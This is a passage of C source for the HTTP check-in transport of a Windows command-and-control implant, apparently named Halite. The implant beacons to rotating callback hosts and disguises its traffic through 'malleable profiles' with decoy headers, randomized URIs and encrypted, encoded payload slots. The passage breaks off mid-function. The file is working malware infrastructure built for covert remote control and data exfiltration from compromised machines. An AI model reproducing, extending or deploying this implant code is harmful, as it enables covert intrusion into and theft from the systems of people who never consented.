#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "http.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "profile.h"
#include "transport.h"
#include "util.h"
#include "wire.h"
#include "wirecrypt.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * Minimal one-shot HTTP/1.1 client, shaped by the malleable profile
 * (docs/protocol.md "Malleable profiles"): one connection per check-in,
 * request sent whole, response read with Content-Length honored (or
 * until close).
 *
 * The profile (generated pic_profile.h, see profile.h) decides the verb
 * and URI set (rotated per check-in), the callback host set (rotated
 * per host_rotation, resolved through getaddrinfo when it is a name -
 * the IPv4-literal path stays inet_pton), the static headers/params,
 * the body wrappers, where the check-in components ride (whole frame
 * vs the mapped slots) and where the response is extracted from. With
 * the default profile the request is byte-identical to the legacy
 * fixed contract.
 *
 * Networking deliberately mirrors the verified one-shot probe (httptest):
 *   - Winsock is initialized ONCE per process (net_wsa_init; a
 *     WSAStartup/WSACleanup pair around every request churns the winsock
 *     state and proved flaky on some VMs' bridged NICs).
 *   - Plain blocking connect with socket send/recv timeouts, instead of
 *     the old FIONBIO + select() connect dance.
 *
 * HALITE_HTTPS (baked in by the payload builder when the listener
 * carried a certificate — docs/protocol.md "HTTPS listeners") swaps the
 * raw socket for WinHTTP over TLS (see http_post_tls below): the SAME
 * shaped request rides WINHTTP_FLAG_SECURE instead of the hand-rolled
 * client. winhttp.dll is already a runtime-resolved module (the DoH
 * transport uses it), so both code paths share one api table.
 */

#ifdef HALITE_HTTPS
#include <winhttp.h> /* after implant.h's windows.h (doh.c pattern) */
#endif

/* The profile's brace-initialized tables get static storage so they can be
 * indexed (a bare {"a","b"}[0] is not valid C). Every macro is always
 * defined (profile.h falls back to the built-in defaults), and every
 * indexing site is guarded by its COUNT. */
static const char *const g_profile_uris[] = HALITE_PROFILE_URIS;
static const char *const g_profile_hosts[] = HALITE_PROFILE_HOSTS;
static const char *const g_profile_header_names[] = HALITE_PROFILE_HEADER_NAMES;
static const char *const g_profile_header_values[] = HALITE_PROFILE_HEADER_VALUES;
static const int g_profile_header_probability[] = HALITE_PROFILE_HEADER_PROBABILITY;

/* Expands the %{agent_id} template token into *out* (a template without
 * the token is copied through verbatim). The server matches the token
 * as an id-shaped path run. */
static void render_uri_template(const char *tpl, const char *agent_id,
                                strbuf *out)
{
    static const char TOKEN[] = "%{agent_id}";
    const size_t tok_len = sizeof(TOKEN) - 1;
    const char *p = tpl;
    for (;;) {
        const char *hit = strstr(p, TOKEN);
        if (!hit) {
            sb_append(out, p, strlen(p));
            return;
        }
        sb_append(out, p, (size_t)(hit - p));
        sb_append(out, agent_id, strlen(agent_id));
        p = hit + tok_len;
    }
}
static const char *const g_profile_param_names[] = HALITE_PROFILE_PARAM_NAMES;
static const char *const g_profile_param_values[] = HALITE_PROFILE_PARAM_VALUES;

#ifndef HALITE_HTTPS
/* Raw-socket client helpers: the HTTPS variant (WinHTTP) never parses
 * these by hand — WinHTTP decodes chunked framing and reports the
 * status/headers itself. */

/* Finds "Content-Length: <n>" in a header block (case-insensitive). */
static long long header_content_length(const char *head, size_t head_len)
{
    static const char key[] = "content-length:";
    for (size_t i = 0; i + sizeof(key) - 1 <= head_len; i++) {
        size_t j;
        for (j = 0; j < sizeof(key) - 1; j++) {
            char a = head[i + j];
            if (a >= 'A' && a <= 'Z') {
                a = (char)(a - 'A' + 'a');
            }
            if (a != key[j]) {
                break;
            }
        }
        if (j == sizeof(key) - 1) {
            const char *p = head + i + sizeof(key) - 1;
            const char *end = head + head_len;
            while (p < end && (*p == ' ' || *p == '\t')) {
                p++;
            }
            long long n = 0;
            while (p < end && *p >= '0' && *p <= '9') {
                n = n * 10 + (*p++ - '0');
                if (n > IMPLANT_MAX_RESPONSE) {
                    return IMPLANT_MAX_RESPONSE + 1;
                }
            }
            return n;
        }
    }
    return -1;
}

/* True when the header block declares "Transfer-Encoding: chunked"
 * (case-insensitive). Only the transfer-encoding header's value counts;
 * other codings (gzip etc.) are ignored — the server never compresses. */
static int header_is_chunked(const char *head, size_t head_len)
{
    static const char key[] = "transfer-encoding:";
    for (size_t i = 0; i + sizeof(key) - 1 <= head_len; i++) {
        size_t j;
        for (j = 0; j < sizeof(key) - 1; j++) {
            char a = head[i + j];
            if (a >= 'A' && a <= 'Z') {
                a = (char)(a - 'A' + 'a');
            }
            if (a != key[j]) {
                break;
            }
        }
        if (j != sizeof(key) - 1) {
            continue;
        }
        /* Scan this header's value (up to CRLF) for the "chunked" token. */
        const char *p = head + i + sizeof(key) - 1;
        const char *end = head + head_len;
        while (p < end && !(*p == '\r' && p + 1 < end && p[1] == '\n')) {
            if (p + sizeof("chunked") - 1 <= end) {
                int hit = 1;
                for (size_t k = 0; k < sizeof("chunked") - 1; k++) {
                    char a = p[k];
                    if (a >= 'A' && a <= 'Z') {
                        a = (char)(a - 'A' + 'a');
                    }
                    if (a != "chunked"[k]) {
                        hit = 0;
                        break;
                    }
                }
                if (hit) {
                    return 1;
                }
            }
            p++;
        }
    }
    return 0;
}
#endif /* !HALITE_HTTPS */

/* Finds one header by name (case-insensitive) in a raw header block.
 * *val points at the value (leading spaces/tabs skipped), *val_len is
 * its length (trailing spaces/tabs and the CRLF trimmed). The pointers
 * reference the raw buffer. 1 when found. Only the named-header
 * response placement uses it. */
#if HALITE_PROFILE_RESPONSE_FROM == 1
static int header_find(const char *head, size_t head_len, const char *name,
                       const char **val, size_t *val_len)
{
    size_t name_len = strlen(name);
    size_t i = 0;
    while (i < head_len) {
        /* End of this header line (the status line simply never matches
         * a name: it carries no colon before its end). */
        size_t line_end = i;
        while (line_end < head_len &&
               !(line_end + 1 < head_len && head[line_end] == '\r' &&
                 head[line_end + 1] == '\n')) {
            line_end++;
        }
        size_t colon = i;
        while (colon < line_end && head[colon] != ':') {
            colon++;
        }
        if (colon < line_end && colon - i == name_len) {
            int hit = 1;
            for (size_t k = 0; k < name_len; k++) {
                char a = head[i + k];
                char b = name[k];
                if (a >= 'A' && a <= 'Z') {
                    a = (char)(a - 'A' + 'a');
                }
                if (b >= 'A' && b <= 'Z') {
                    b = (char)(b - 'A' + 'a');
                }
                if (a != b) {
                    hit = 0;
                    break;
                }
            }
            if (hit) {
                const char *v = head + colon + 1;
                size_t vl = line_end - colon - 1;
                while (vl && (*v == ' ' || *v == '\t')) {
                    v++;
                    vl--;
                }
                while (vl && (v[vl - 1] == ' ' || v[vl - 1] == '\t')) {
                    vl--;
                }
                *val = v;
                *val_len = vl;
                return 1;
            }
        }
        i = line_end + 2; /* skip the CRLF */
    }
    return 0;
}
#endif /* HALITE_PROFILE_RESPONSE_FROM == 1 */

#ifndef HALITE_HTTPS
/*
 * Strips HTTP/1.1 chunked transfer framing from a response body:
 * "<hex-size>[;ext]\r\n<bytes>\r\n" repeated, terminated by a zero-size
 * chunk (any trailers after it are ignored). Returns a NUL-terminated
 * copy (*out_len = decoded length) or NULL on malformed framing. The
 * server pins Content-Length so this only ever fires for a proxy in the
 * middle or a peer that chunks anyway — the framing is then invisible
 * to the wire frame parser otherwise.
 */
static char *dechunk_body(const char *body, size_t body_len, size_t *out_len)
{
    strbuf out;
    sb_init(&out);
    size_t i = 0;
    for (;;) {
        /* Chunk header: hex size, optional ";ext" to end of line, CRLF. */
        long long size = 0;
        int have_digit = 0;
        while (i < body_len) {
            if (body[i] == '\r' && i + 1 < body_len && body[i + 1] == '\n') {
                break;
            }
            if (body[i] == ';') {
                while (i < body_len &&
                       !(body[i] == '\r' && i + 1 < body_len &&
                         body[i + 1] == '\n')) {
                    i++;
                }
                break;
            }
            int v;
            char c = body[i];
            if (c >= '0' && c <= '9') {
                v = c - '0';
            } else if (c >= 'a' && c <= 'f') {
                v = c - 'a' + 10;
            } else if (c >= 'A' && c <= 'F') {
                v = c - 'A' + 10;
            } else {
                sb_free(&out);
                return NULL; /* garbage in the size line */
            }
            if (size > IMPLANT_MAX_RESPONSE) {
                sb_free(&out);
                return NULL;
            }
            size = size * 16 + v;
            have_digit = 1;
            i++;
        }
        if (!have_digit || i + 1 >= body_len) {
            sb_free(&out);
            return NULL; /* truncated size line */
        }
        i += 2; /* skip CRLF */
        if (size == 0) {
            break; /* last chunk; trailers ignored */
        }
        if ((size_t)size > body_len - i) {
            sb_free(&out);
            return NULL; /* chunk runs past the received bytes */
        }
        if (sb_append(&out, body + i, (size_t)size) != 0) {
            sb_free(&out);
            return NULL;
        }
        i += (size_t)size;
        if (i + 1 >= body_len || body[i] != '\r' || body[i + 1] != '\n') {
            sb_free(&out);
            return NULL; /* missing chunk-terminating CRLF */
        }
        i += 2;
    }
    const size_t decoded_len = out.len; /* sb_free zeroes len: read it now */
    char *decoded = (char *)xmalloc(decoded_len + 1);
    if (!decoded) {
        sb_free(&out);
        return NULL;
    }
    if (decoded_len > 0) {
        memcpy(decoded, out.data, decoded_len);
    }
    decoded[decoded_len] = '\0';
    sb_free(&out);
    *out_len = decoded_len;
    return decoded;
}

/* Reads until the response is complete: either Content-Length bytes past the
 * header block, or peer close (when no Content-Length is present). Returns
 * total bytes read, -1 on socket error. (SO_RCVTIMEO is set at socket
 * creation in http_connect, bounding each recv below.) */
static long long recv_all(SOCKET s, strbuf *sb)
{
    char      buf[16384];
    long long total = 0;
    long long expected = -1; /* -1 = unknown, 0 = no length (read till close) */
    size_t    sep_scan = 0;  /* bytes of sb already searched for header end */

    for (;;) {
        int n = api.recv(s, buf, sizeof(buf), 0);
        if (n > 0) {
            sb_append(sb, buf, (size_t)n);
            total += n;

            if (expected < 0 && sb->data) {
                /* Look for the header/body separator, then the length. */
                for (size_t i = sep_scan; i + 3 < sb->len; i++) {
                    if (sb->data[i] == '\r' && sb->data[i + 1] == '\n' &&
                        sb->data[i + 2] == '\r' && sb->data[i + 3] == '\n') {
                        long long cl = header_content_length(sb->data, i);
                        expected = cl >= 0 ? (long long)i + 4 + cl : 0;
                        break;
                    }
                }
                sep_scan = sb->len > 3 ? sb->len - 3 : 0;
            }
            if (expected > 0 && total >= expected) {
                break;
            }
            if ((size_t)total > IMPLANT_MAX_RESPONSE) {
                break;
            }
        } else if (n == 0) {
            break; /* orderly shutdown */
        } else {
            int err = api.WSAGetLastError();
            if (err == WSAETIMEDOUT || err == WSAEWOULDBLOCK) {
                break;
            }
            if (err == WSAECONNRESET) {
                break; /* server may close after sending the body */
            }
            return -1;
        }
    }
    return total;
}

/* send() on a blocking socket may transfer fewer bytes than requested
 * (SO_SNDTIMEO expiring mid-transfer is the common case); loop until the
 * whole request is out, resuming after WSAEINTR. Returns 0 on success,
 * -1 on error (the beacon loop retries the whole check-in). */
static int send_all(SOCKET s, const char *data, size_t len)
{
    size_t sent = 0;
    while (sent < len) {
        int n = api.send(s, data + sent, (int)(len - sent), 0);
        if (n < 0) {
            if (api.WSAGetLastError() == WSAEINTR) {
                continue;
            }
            return -1;
        }
        if (n == 0) {
            return -1; /* a blocking send only returns 0 when len == 0 */
        }
        sent += (size_t)n;
    }
    return 0;
}
#endif /* !HALITE_HTTPS */

/*
 * Picks this check-in's callback host: the profile's rotation set per
 * host_rotation (0 none = first, 1 random = uniform, 2 round-robin =
 * cycling static counter), or the baked-in endpoint when the profile
 * carries no hosts. *picked is 1 when a profile host was selected (the
 * Host header then rides that name instead of host:port).
 */
static const char *pick_host(const implant_config *cfg, int *picked)
{
    *picked = 0;
    if (HALITE_PROFILE_HOST_COUNT > 0) {
        int idx;
        /* The COUNT > 1 guards keep the modulo out of the compiled code
         * when there is only one host (or none) to pick from. */
#if HALITE_PROFILE_HOST_ROTATION == 2 && HALITE_PROFILE_HOST_COUNT > 1
        static unsigned rr = 0;
        idx = (int)(rr++ % (unsigned)HALITE_PROFILE_HOST_COUNT);
#elif HALITE_PROFILE_HOST_ROTATION == 1 && HALITE_PROFILE_HOST_COUNT > 1
        idx = rand() % HALITE_PROFILE_HOST_COUNT;
#else
        idx = 0;
#endif
        const char *h = g_profile_hosts[idx];
        if (h && h[0]) {
            *picked = 1;
            return h;
        }
    }
    return cfg->host;
}

#ifndef HALITE_HTTPS
/*
 * Connects to host:port. IPv4-literal fast path (today's inet_pton
 * behavior); anything else - a profile rotation host is a DNS name -
 * goes through getaddrinfo, trying each result until one connects (v6
 * works free when the OS returns it). Returns a connected socket or
 * INVALID_SOCKET.
 */
static SOCKET http_connect(const char *host, int port)
{
    DWORD timeout = IMPLANT_NET_TIMEOUT;
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = api.htons((unsigned short)port);

    if (api.inet_pton(AF_INET, host, &addr.sin_addr) == 1) {
        SOCKET s = api.socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (s == INVALID_SOCKET) {
            return INVALID_SOCKET;
        }
        net_sock_no_inherit(s); /* task children must not inherit it */
        api.setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&timeout,
                       sizeof(timeout));
        api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout,
                       sizeof(timeout));
        if (api.connect(s, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
            return s;
        }
        api.closesocket(s);
        return INVALID_SOCKET;
    }

    if (!api.getaddrinfo || !api.freeaddrinfo) {
        return INVALID_SOCKET;
    }
    struct addrinfo hints;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    char portstr[8];
    {
        /* No snprintf dependency: the port is a bounded integer. */
        char tmp[8];
        int tl = 0;
        int p = port;
        do {
            tmp[tl++] = (char)('0' + p % 10);
            p /= 10;
        } while (p > 0 && tl < (int)sizeof(tmp));
        int pl = 0;
        while (tl > 0) {
            portstr[pl++] = tmp[--tl];
        }
        portstr[pl] = '\0';
    }
    struct addrinfo *res = NULL;
    if (api.getaddrinfo(host, portstr, (const void *)&hints,
                        (void *)&res) != 0) {
        return INVALID_SOCKET;
    }
    SOCKET s = INVALID_SOCKET;
    for (struct addrinfo *ai = res; ai; ai = ai->ai_next) {
        s = api.socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
        if (s == INVALID_SOCKET) {
            continue;
        }
        net_sock_no_inherit(s); /* task children must not inherit it */
        api.setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&timeout,
                       sizeof(timeout));
        api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout,
                       sizeof(timeout));
        if (api.connect(s, ai->ai_addr, (int)ai->ai_addrlen) == 0) {
            break;
        }
        api.closesocket(s);
        s = INVALID_SOCKET;
    }
    api.freeaddrinfo(res);
    return s;
}
#endif /* !HALITE_HTTPS */

/*
 * Splits a check-in frame's TLV stream into the five canonical component
 * runs (identity, os_info, results, uploads, relays), re-emitting each
 * record's raw TLV bytes. Unknown tags are dropped (a mapped profile
 * has no slot for them - mirrors the server's split_components). Returns
 * 0 on success, -1 on a malformed frame / OOM.
 */
static int split_checkin_components(const uint8_t *frame, size_t frame_len,
                                    strbuf runs[5])
{
    uint8_t kind;
    const void *stream;
    size_t stream_len;
    if (wire_frame_parse(frame, frame_len, &kind, &stream, &stream_len) != 0) {
        return -1;
    }
    if (kind != WIRE_KIND_CHECKIN) {
        return -1;
    }
    wire_reader r;
    wire_reader_init(&r, stream, stream_len);
    for (;;) {
        uint8_t tag;
        const void *val;
        size_t val_len;
        int st = wire_next(&r, &tag, &val, &val_len);
        if (st == 0) {
            break; /* clean end of stream */
        }
        if (st < 0) {
            return -1;
        }
        int comp = profile_component_of_tag(tag);
        if (comp < 0) {
            continue;
        }
        /* Re-emit the record verbatim: tag + u32 LE length + value. */
        uint8_t hdr[5];
        hdr[0] = tag;
        hdr[1] = (uint8_t)(val_len & 0xFF);
        hdr[2] = (uint8_t)((val_len >> 8) & 0xFF);
        hdr[3] = (uint8_t)((val_len >> 16) & 0xFF);
        hdr[4] = (uint8_t)((val_len >> 24) & 0xFF);
        if (sb_append(&runs[comp], hdr, sizeof(hdr)) != 0 ||
            sb_append(&runs[comp], val, val_len) != 0) {
            return -1;
        }
    }
    return 0;
}

/*
 * Shapes the check-in frame into the request's pieces per the profile:
 * *body (the placed bytes), *hdr_lines ("Name: value\r\n" lines for the
 * mapped header slots) and *query (the "?"-prefixed query string: the
 * static params in config order, then the mapped parameter slots).
 *
 * Mapping absent => the whole frame rides the body (wrapped in
 * prepend/append, frame-level crypt when enabled). Mapping present =>
 * the frame header is dropped; each slot packs its components in
 * canonical order and runs its own transform chain (crypt -> encoding)
 * before placement. Mirrors Profile#place_checkin_frame byte-for-byte.
 */
static int shape_checkin(const uint8_t *frame, size_t frame_len,
                         strbuf *body, strbuf *hdr_lines, strbuf *query)
{
    sb_init(body);
    sb_init(hdr_lines);
    sb_init(query);

    /* Static query params first (config order). */
    for (int i = 0; i < HALITE_PROFILE_PARAM_COUNT; i++) {
        char *enc = profile_percent_encode(g_profile_param_values[i]);
        if (!enc) {
            return -1;
        }
        sb_append(query, query->len ? "&" : "?", 1);
        sb_appendf(query, "%s=%s", g_profile_param_names[i], enc);
        xfree(enc);
    }

    if (!HALITE_PROFILE_MAPPING_PRESENT) {
        /* Whole-frame mode. */
        const uint8_t *unit = frame;
        size_t unit_len = frame_len;
        uint8_t *blob = NULL;
        if (HALITE_PROFILE_CRYPT_PRESENT) {
            const uint8_t *key;
            profile_crypt_key(&key);
            blob = (uint8_t *)xmalloc(frame_len + WIRECRYPT_NONCE_LEN);
            if (!blob) {
                return -1;
            }
            long total = wirecrypt_encrypt(HALITE_PROFILE_CRYPT_MODE, key,
                                           frame, frame_len, blob);
            if (total < 0) {
                xfree(blob);
                return -1;
            }
            unit = blob;
            unit_len = (size_t)total;
        }
        if (HALITE_PROFILE_PREPEND[0]) {
            sb_append(body, HALITE_PROFILE_PREPEND,
                      strlen(HALITE_PROFILE_PREPEND));
        }
        sb_append(body, unit, unit_len);
        if (HALITE_PROFILE_APPEND[0]) {
            sb_append(body, HALITE_PROFILE_APPEND,
                      strlen(HALITE_PROFILE_APPEND));
        }
        xfree(blob);
        return 0;
    }

    /* Mapped mode: split the frame into components, then pack each
     * slot (in slot order) from its components in canonical order. */
    strbuf runs[5];
    for (int i = 0; i < 5; i++) {
        sb_init(&runs[i]);
    }
    int rc = split_checkin_components(frame, frame_len, runs);

    const uint8_t *key = NULL;
    int have_key = 0;
    if (rc == 0) {
        size_t slot_count;
        const profile_slot *slots = profile_slots(&slot_count);
        for (size_t si = 0; si < slot_count && rc == 0; si++) {
            const profile_slot *slot = &slots[si];
            strbuf plain;
            sb_init(&plain);
            for (int c = 0; c < 5; c++) {
                if (profile_component_slot(c) != (int)si) {
                    continue;
                }
                if (runs[c].len &&
                    sb_append(&plain, runs[c].data, runs[c].len) != 0) {
                    rc = -1;
                    break;
                }
            }
            if (rc != 0) {
                sb_free(&plain);
                break;
            }
            if (plain.len == 0) {
                /* Empty slot: no contribution (the server skips missing
                 * and empty slots the same way). */
                sb_free(&plain);
                continue;
            }

            /* Transform chain: crypt (when the slot opts in) -> encoding. */
            uint8_t *blob = NULL;
            const void *unit = plain.data;
            size_t unit_len = plain.len;
            int smode = profile_slot_crypt_mode(slot->crypt);
            if (smode >= 0) {
                if (!have_key) {
                    profile_crypt_key(&key);
                    have_key = 1;
                }
                blob = (uint8_t *)xmalloc(unit_len + WIRECRYPT_NONCE_LEN);
                if (!blob) {
                    rc = -1;
                    sb_free(&plain);
                    break;
                }
                long total = wirecrypt_encrypt(smode, key, unit, unit_len,
                                               blob);
                if (total < 0) {
                    xfree(blob);
                    rc = -1;
                    sb_free(&plain);
                    break;
                }
                unit = blob;
                unit_len = (size_t)total;
            }
            size_t enc_len = 0;
            char *encoded = profile_encode(slot->encoding, unit, unit_len,
                                           &enc_len);
            xfree(blob);
            sb_free(&plain);
            if (!encoded) {
                rc = -1;
                break;
            }

            /* Placement. */
            if (slot->kind == PROFILE_LOC_BODY) {
                if (HALITE_PROFILE_PREPEND[0] && body->len == 0) {
                    sb_append(body, HALITE_PROFILE_PREPEND,
                              strlen(HALITE_PROFILE_PREPEND));
                }
                sb_append(body, encoded, enc_len);
                if (HALITE_PROFILE_APPEND[0]) {
                    sb_append(body, HALITE_PROFILE_APPEND,
                              strlen(HALITE_PROFILE_APPEND));
                }
            } else if (slot->kind == PROFILE_LOC_HEADER) {
                sb_appendf(hdr_lines, "%s: %s\r\n", slot->name, encoded);
            } else { /* PROFILE_LOC_PARAM */
                /* Raw slot values ride the query string percent-encoded
                 * (the other alphabets are URL-safe as they are). */
                sb_append(query, query->len ? "&" : "?", 1);
                if (slot->encoding == PROFILE_ENC_RAW) {
                    char *penc = profile_percent_encode(encoded);
                    if (!penc) {
                        xfree(encoded);
                        rc = -1;
                        break;
                    }
                    sb_appendf(query, "%s=%s", slot->name, penc);
                    xfree(penc);
                } else {
                    sb_appendf(query, "%s=%s", slot->name, encoded);
                }
            }
            xfree(encoded);
        }
    }
    for (int i = 0; i < 5; i++) {
        sb_free(&runs[i]);
    }
    return rc;
}

/*
 * data_jitter: the server pads the response with random chars INSIDE the
 * placed unit (before any append wrapper, in the encoding's own alphabet).
 * The frame's declared body length says where the frame really ends, so
 * trim the padding back off — a no-op when nothing was padded (and when
 * the unit is not a well-formed frame at all, the parser reports it).
 */
static size_t trim_response_frame(const unsigned char *frame, size_t len)
{
    if (len >= WIRE_HEADER_LEN && memcmp(frame, "HLT", 3) == 0 &&
        frame[3] == WIRE_VERSION) {
        uint32_t decl = (uint32_t)frame[5] | ((uint32_t)frame[6] << 8) |
                        ((uint32_t)frame[7] << 16) |
                        ((uint32_t)frame[8] << 24);
        uint64_t total = (uint64_t)WIRE_HEADER_LEN + decl;
        if ((uint64_t)len > total) {
            return (size_t)total;
        }
    }
    return len;
}

/*
 * Applies the profile's response placement to a raw response: picks the
 * placed unit (the body, or the named response header), strips the
 * prepend/append wrappers, decodes the response encoding and decrypts
 * the profile crypt. Returns a fresh NUL-terminated allocation (the
 * frame) or NULL; *out_len receives its length.
 */
static char *extract_response(const char *raw, size_t raw_len,
                              size_t head_len, const char *body,
                              size_t body_len, size_t *out_len)
{
    const char *unit = body;
    size_t unit_len = body_len;

#if HALITE_PROFILE_RESPONSE_FROM == 1
    /* Named-header placement: the body is empty, the unit rides the
     * response header. */
    const char *hv;
    size_t hv_len;
    if (!header_find(raw, head_len, HALITE_PROFILE_RESPONSE_HEADER, &hv,
                     &hv_len)) {
        debug_log("http: response header %s absent",
                  HALITE_PROFILE_RESPONSE_HEADER);
        return NULL;
    }
    unit = hv;
    unit_len = hv_len;
#else
    /* Body placement (a "parameter" response is rejected at validation,
     * so it lands here too): strip the prepend/append wrappers
     * when present - tolerant when absent, a proxy may have eaten them. */
    if (HALITE_PROFILE_PREPEND[0]) {
        size_t pl = strlen(HALITE_PROFILE_PREPEND);
        if (unit_len >= pl && memcmp(unit, HALITE_PROFILE_PREPEND, pl) == 0) {
            unit += pl;
            unit_len -= pl;
        }
    }
    if (HALITE_PROFILE_APPEND[0]) {
        size_t al = strlen(HALITE_PROFILE_APPEND);
        if (unit_len >= al &&
            memcmp(unit + unit_len - al, HALITE_PROFILE_APPEND, al) == 0) {
            unit_len -= al;
        }
    }
#endif

    size_t dec_len = 0;
    unsigned char *decoded =
        profile_decode(HALITE_PROFILE_RESPONSE_ENCODING, unit, unit_len,
                       &dec_len);
    if (!decoded) {
        debug_log("http: response encoding mismatch (%lu bytes)",
                  (unsigned long)unit_len);
        return NULL;
    }
    if (dec_len > IMPLANT_MAX_RESPONSE) {
        xfree(decoded);
        return NULL;
    }

    if (HALITE_PROFILE_CRYPT_PRESENT) {
        const uint8_t *key;
        profile_crypt_key(&key);
        char *out = (char *)xmalloc(dec_len + 1);
        if (!out) {
            xfree(decoded);
            return NULL;
        }
        long flen = wirecrypt_decrypt(HALITE_PROFILE_CRYPT_MODE, key,
                                      (const uint8_t *)decoded, dec_len,
                                      (uint8_t *)out);
        xfree(decoded);
        if (flen < 0) {
            xfree(out);
            debug_log("http: response crypt unit too short");
            return NULL;
        }
        size_t trimmed =
            trim_response_frame((const unsigned char *)out, (size_t)flen);
        out[trimmed] = '\0';
        *out_len = trimmed;
        return out;
    }

    *out_len = trim_response_frame(decoded, dec_len);
    return (char *)decoded;
}

#ifndef HALITE_HTTPS
/*
 * The raw-socket carrier: one connection per check-in, the request sent
 * whole, the response read with Content-Length honored (or until close).
 * *host* is the picked callback host, *picked* 1 when it came from the
 * profile's rotation set (the Host header then rides that name), *uri*
 * the rendered request path and *query* its "?"-prefixed query string.
 */
static int http_post_plain(const implant_config *cfg, const char *host,
                           int picked, const char *uri, const strbuf *query,
                           const strbuf *req_body, const strbuf *hdr_lines,
                           const char *agent_key, transport_response *resp)
{
    /* Winsock is up: the beacon loop called the vtable's init() once - but
     * a failed init is not fatal, so re-check the slots before use. */
    if (!net_ws_ok()) {
        debug_log("http: ws2_32 slots unresolved");
        return -1;
    }

    int rc = -1;
    debug_log("http: connecting to %s:%d ...", host, cfg->port);
    SOCKET s = http_connect(host, cfg->port);
    if (s == INVALID_SOCKET) {
        debug_log("http: connect to %s:%d failed (err=%d)", host, cfg->port,
                  api.WSAGetLastError());
    } else {
        debug_log("http: connected");
        /* Build the request. The default profile reproduces the legacy
         * fixed contract byte-for-byte (no UA, no extra headers, no
         * query, the frame verbatim in the body). NB: the space before
         * HTTP/1.1 is load-bearing — without it the URI and the version
         * run together ("...checkinHTTP/1.1"), the request line has one
         * token short and every server answers a bare 400 whose text
         * body fails the HLT magic check ("malformed check-in response"). */
        strbuf req;
        sb_init(&req);
        sb_appendf(&req, "%s %s%s HTTP/1.1\r\n", HALITE_PROFILE_VERB, uri,
                   query->len ? query->data : "");
        if (HALITE_PROFILE_HOST_HEADER[0]) {
            sb_appendf(&req, "Host: %s\r\n", HALITE_PROFILE_HOST_HEADER);
        } else if (picked) {
            sb_appendf(&req, "Host: %s\r\n", host);
        } else {
            sb_appendf(&req, "Host: %s:%d\r\n", cfg->host, cfg->port);
        }
        if (HALITE_PROFILE_USER_AGENT[0]) {
            sb_appendf(&req, "User-Agent: %s\r\n",
                       HALITE_PROFILE_USER_AGENT);
        }
        /* Only when non-empty: the server treats a PRESENT empty header
         * as the key (and rejects it), shadowing the in-frame CI_KEY -
         * a CLI run with an empty key would loop on 401 forever. */
        if (agent_key && agent_key[0]) {
            sb_appendf(&req, "X-Agent-Key: %s\r\n", agent_key);
        }
        sb_appendf(&req, "Content-Type: application/octet-stream\r\n");
        sb_appendf(&req, "Content-Length: %zu\r\n", req_body->len);
        sb_appendf(&req, "Connection: close\r\n");
        for (int i = 0; i < HALITE_PROFILE_HEADER_COUNT; i++) {
            /* Per-header probability (0-100): this check-in sends the
             * header only when the roll comes up under it (100 = always).
             * The server never looks for decoy headers, so a skipped one
             * is simply absent from this request. */
            int prob = g_profile_header_probability[i];
            if (prob < 100 && (rand() % 100) >= prob) {
                continue;
            }
            sb_appendf(&req, "%s: %s\r\n", g_profile_header_names[i],
                       g_profile_header_values[i]);
        }
        if (hdr_lines->len) {
            sb_append(&req, hdr_lines->data, hdr_lines->len);
        }
        sb_append(&req, "\r\n", 2);
        sb_append(&req, req_body->data, req_body->len);

        transport_response out = {0, NULL, 0};
        if (send_all(s, req.data, req.len) == 0) {
            debug_log("http: request sent (%lu bytes, body %lu bytes)",
                      (unsigned long)req.len,
                      (unsigned long)req_body->len);
            strbuf raw;
            sb_init(&raw);
            long long got = recv_all(s, &raw);
            if (got < 0) {
                debug_log("http: recv failed (err=%d)", api.WSAGetLastError());
            } else if (got == 0) {
                debug_log("http: connection closed with no response");
            } else {
                debug_log("http: response received (%lld bytes)", got);
                /* Split headers from body. */
                char *sep = NULL;
                for (size_t i = 0; i + 3 < raw.len; i++) {
                    if (raw.data[i] == '\r' && raw.data[i + 1] == '\n' &&
                        raw.data[i + 2] == '\r' && raw.data[i + 3] == '\n') {
                        sep = raw.data + i + 4;
                        break;
                    }
                }
                if (sep) {
                    size_t head_len = (size_t)(sep - raw.data - 4);
                    /* "HTTP/1.1 <status> [<reason>]" - the status is
                     * validated independently of the reason phrase (a
                     * legal "HTTP/1.1 200\r\n\r\n" carries none, and the
                     * old head_len > 12 gate dropped its status to zero,
                     * so the check-in never acknowledged). Digits are
                     * parsed by hand: atoi on an unbounded digit run is
                     * signed-overflow UB. */
                    out.status = 0;
                    if (head_len >= 12 && strncmp(raw.data, "HTTP/", 5) == 0) {
                        int status = 0;
                        int digits = 0;
                        for (size_t i = 9; i < head_len && digits < 3; i++) {
                            char c = raw.data[i];
                            if (c < '0' || c > '9') {
                                break;
                            }
                            status = status * 10 + (c - '0');
                            digits++;
                        }
                        if (digits >= 3) {
                            out.status = status;
                        }
                    }
                    size_t wire_body_len = raw.len - (size_t)(sep - raw.data);
                    const char *wire_body = sep;
                    char *decoded = NULL;
                    /* Chunked framing (a proxy in the middle, or a peer
                     * that chunks anyway — recv_all read till close since
                     * no Content-Length was pinned): strip it so the body
                     * is the bare frame. */
                    if (header_is_chunked(raw.data, head_len)) {
                        size_t decoded_len = 0;
                        decoded = dechunk_body(wire_body, wire_body_len,
                                               &decoded_len);
                        if (!decoded) {
                            debug_log("http: malformed chunked body "
                                      "(%lu bytes)",
                                      (unsigned long)wire_body_len);
                        } else {
                            wire_body = decoded;
                            wire_body_len = decoded_len;
                        }
                    }
                    /* Apply the profile's response placement: the unit
                     * is the WHOLE response frame (never split). */
                    size_t frame_len = 0;
                    char *frame = extract_response(raw.data, raw.len,
                                                   head_len, wire_body,
                                                   wire_body_len, &frame_len);
                    if (frame) {
                        out.body = frame;
                        out.body_len = frame_len;
                        debug_log("http: status %d, frame %lu bytes",
